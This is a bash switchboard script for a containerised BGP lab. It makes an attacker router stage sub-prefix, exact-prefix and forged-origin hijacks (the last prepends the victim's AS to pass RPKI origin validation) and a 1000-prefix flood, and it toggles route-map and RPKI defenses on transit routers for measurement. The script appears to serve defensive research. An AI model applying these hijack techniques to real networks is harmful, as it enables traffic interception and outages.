#!/bin/bash
# Attack / defense switchboard for the projet-bgp lab (run from WSL/Linux).
# All changes are live in vtysh and NOT saved (no "write memory"):
# destroy + deploy always brings the lab back to the configs in the repo.
#
#   ./attack.sh clear          A-R announces nothing malicious (clean baseline)
#   ./attack.sh subprefix      A-R announces 198.51.100.0/25              (sub-prefix hijack)
#   ./attack.sh exact          A-R announces 198.51.100.0/24              (exact-prefix / MOAS hijack)
#   ./attack.sh forged         A-R announces /24 with path "65030 65010"  (forged origin, passes ROV)
#   ./attack.sh forged-sub     A-R announces /25 with path "65030 65010"
#   ./attack.sh flood [N]      A-R announces N bogus /24s (default 1000)  (max-prefix / load test)
#   ./attack.sh policy-off     T-V/T-A/T-C: remove the inbound route-map on eBGP ("trusting" BGP)
#   ./attack.sh policy-on      T-V/T-A/T-C: re-apply the inbound route-map from the startup config
#   ./attack.sh rtr-start [roas.json]   start the RTR cache (StayRTR) at 172.20.20.13:8282
#   ./attack.sh rtr-stop       stop the RTR cache (validator outage)
#   ./attack.sh status         RPKI state on T-A + routes received vs accepted from A-R
# (rov-off / rov-on are aliases of policy-off / policy-on)
L=clab-projet-bgp
AR="docker exec $L-A-R vtysh"
REPO="$(cd "$(dirname "$0")/.." && pwd)"
[ -f "$REPO/rpki/roas.json" ] || REPO=~/Projet-BGP
declare -A EBGP=([T-V]=192.0.2.6 [T-A]=192.0.2.9 [T-C]=192.0.2.11)

ar_reset() {   # remove every malicious announcement from A-R
  # one vtysh call per command: vtysh stops at the first failing -c
  local bgp=(-c "conf t" -c "router bgp 65030" -c "address-family ipv4 unicast")
  for c in "no network 198.51.100.0/25" "no network 198.51.100.0/24" "no redistribute static" \
           "no neighbor 192.0.2.8 route-map FORGE out"; do $AR "${bgp[@]}" -c "$c" >/dev/null 2>&1; done
  for c in "no ip route 198.51.100.0/24 Null0" "no route-map FORGE"; do $AR -c "conf t" -c "$c" >/dev/null 2>&1; done
  docker exec $L-A-R sh -c "vtysh -c 'show running-config' | grep '^ip route 100\.' | sed 's/^/no /' > /tmp/unflood.conf; \
    [ -s /tmp/unflood.conf ] && vtysh -f /tmp/unflood.conf" >/dev/null 2>&1
}
ar_forge() {   # outbound prepend: A-R sends "65030 65010 ..." = fake origin (the victim)
  $AR -c "conf t" -c "route-map FORGE permit 10" -c "set as-path prepend 65010" -c "exit" \
      -c "router bgp 65030" -c "address-family ipv4 unicast" -c "neighbor 192.0.2.8 route-map FORGE out" >/dev/null
}
ar_announce() { # $1 = prefix
  $AR -c "conf t" -c "ip route $1 Null0" -c "router bgp 65030" -c "address-family ipv4 unicast" -c "network $1" >/dev/null
}
transit() { for r in T-V T-A T-C; do docker exec $L-$r vtysh "$@" >/dev/null; done; }
soft_in() { transit -c "clear bgp ipv4 unicast * soft in"; }
inbound_map() { # $1 router, $2 "running" | "startup" -> name of the inbound route-map on its eBGP neighbor
  local cmd="vtysh -c 'show running-config'"; [ "$2" = startup ] && cmd="cat /etc/frr/frr.conf"
  docker exec $L-$1 sh -c "$cmd" | awk -v n="${EBGP[$1]}" '$1=="neighbor" && $2==n && $3=="route-map" && $5=="in" {print $4}' | head -1
}

case "$1" in
  clear)      ar_reset ;;
  subprefix)  ar_reset; ar_announce 198.51.100.0/25 ;;
  exact)      ar_reset; ar_announce 198.51.100.0/24 ;;
  forged)     ar_reset; ar_forge; ar_announce 198.51.100.0/24 ;;
  forged-sub) ar_reset; ar_forge; ar_announce 198.51.100.0/25 ;;
  flood)
    ar_reset; N=${2:-1000}
    { echo "router bgp 65030"; echo " address-family ipv4 unicast"; echo "  redistribute static"; echo " exit-address-family"; echo "exit"
      for i in $(seq 0 $((N-1))); do echo "ip route 100.$((64 + i/256)).$((i%256)).0/24 Null0"; done; } > /tmp/flood.conf
    docker cp /tmp/flood.conf $L-A-R:/tmp/flood.conf && docker exec $L-A-R vtysh -f /tmp/flood.conf >/dev/null ;;
  policy-off|rov-off)
    for r in T-V T-A T-C; do
      m=$(inbound_map $r running); [ -z "$m" ] && continue
      docker exec $L-$r vtysh -c "conf t" -c "router bgp 65020" -c "address-family ipv4 unicast" \
        -c "neighbor ${EBGP[$r]} soft-reconfiguration inbound" -c "no neighbor ${EBGP[$r]} route-map $m in" >/dev/null
      echo "$r: removed route-map $m"
    done; soft_in ;;
  policy-on|rov-on)
    for r in T-V T-A T-C; do
      m=$(inbound_map $r startup); [ -z "$m" ] && continue
      docker exec $L-$r vtysh -c "conf t" -c "router bgp 65020" -c "address-family ipv4 unicast" \
        -c "neighbor ${EBGP[$r]} soft-reconfiguration inbound" -c "neighbor ${EBGP[$r]} route-map $m in" >/dev/null
      echo "$r: applied route-map $m"
    done; soft_in ;;
  rtr-start)
    F=${2:-$REPO/rpki/roas.json}; D=$(cd "$(dirname "$F")" && pwd)
    docker rm -f rpki-rtr >/dev/null 2>&1
    docker run -d --name rpki-rtr --network clab --ip 172.20.20.13 -v "$D":/rpki:ro \
      rpki/stayrtr -cache "/rpki/$(basename "$F")" -checktime=false >/dev/null
    sleep 5; transit -c "rpki reset"; sleep 8; soft_in
    docker exec $L-T-A vtysh -c "show rpki cache-connection" -c "show rpki prefix-table" ;;
  rtr-stop)   docker rm -f rpki-rtr >/dev/null && echo "RTR cache stopped" ;;
  status)
    docker exec $L-T-A vtysh -c "conf t" -c "router bgp 65020" -c "address-family ipv4 unicast" \
      -c "neighbor 192.0.2.9 soft-reconfiguration inbound" >/dev/null
    docker exec $L-T-A vtysh -c "show rpki cache-connection"
    docker exec $L-T-A vtysh -c "show bgp ipv4 unicast summary" | grep -E "^192\.0\.2\.9"
    echo "--- received from A-R (before policy):"
    docker exec $L-T-A vtysh -c "show bgp ipv4 unicast neighbors 192.0.2.9 received-routes" | grep -E "[0-9.]+/[0-9]+ " | head -20
    echo "--- accepted from A-R (after policy):"
    docker exec $L-T-A vtysh -c "show bgp ipv4 unicast neighbors 192.0.2.9 routes" | grep -E "[0-9.]+/[0-9]+ " | head -20 || echo "  (none)" ;;
  *) sed -n '2,19p' "$0"; exit 1 ;;
esac
case "$1" in status|rtr-start|rtr-stop|policy-*|rov-*) ;; *) echo "done: $1 (wait ~5 s, then ./measure.sh)";; esac
exit 0
